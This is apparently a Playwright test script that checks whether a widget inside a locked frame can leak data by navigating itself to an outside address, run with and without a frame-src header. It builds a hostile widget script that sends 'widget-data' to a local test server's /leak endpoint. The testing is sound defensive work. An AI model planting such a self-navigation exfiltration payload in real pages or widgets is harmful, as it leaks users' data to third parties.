// Does a widget in Producer's locked frame manage to reach an outside address by navigating itself?
const http = require("http"), fs = require("fs"), { chromium } = require("playwright");
const frameJs = fs.readFileSync("" + require("path").join(__dirname, "../../../web/frame.js") + "", "utf8");
const hits = [];
const outside = http.createServer((q, r) => { hits.push(q.url); r.end("<body>navigated</body>"); }).listen(0);
const hostile = `<div class="box">hi</div><script>setTimeout(()=>{ location.href = "http://127.0.0.1:${outside.address().port}/leak?data=" + encodeURIComponent("widget-data"); }, 200);<\/script>`;
async function run(withHeader) {
  const page = http.createServer((q, r) => {
    const h = { "Content-Type": "text/html" };
    if (withHeader) h["Content-Security-Policy"] = "frame-src 'none'";
    r.writeHead(200, h);
    r.end(`<body><script>${frameJs.replace(/<\/script/g,"<\\/script")}<\/script><script>document.body.appendChild(ProducerFrame.create("t", ${JSON.stringify(hostile).replace(/</g,"\\u003c")}));<\/script></body>`);
  }).listen(0);
  hits.length = 0;
  const b = await chromium.launch(); const p = await b.newPage();
  let ready = 0; await p.exposeFunction("gotReady", () => ready++);
  await p.addInitScript(() => addEventListener("message", e => { if (e.data && e.data.type === "ready") window.gotReady(); }));
  await p.goto(`http://127.0.0.1:${page.address().port}/`);
  await p.waitForTimeout(1500);
  console.log(`parent frame-src header: ${withHeader ? "yes" : "no "} | widget ran (ready msgs): ${ready} | requests that reached outside server: ${hits.length} ${hits[0] || ""}`);
  await b.close(); page.close();
}
(async () => { console.log("Chromium", (await (await chromium.launch()).version())); await run(false); await run(true); outside.close(); process.exit(0); })();
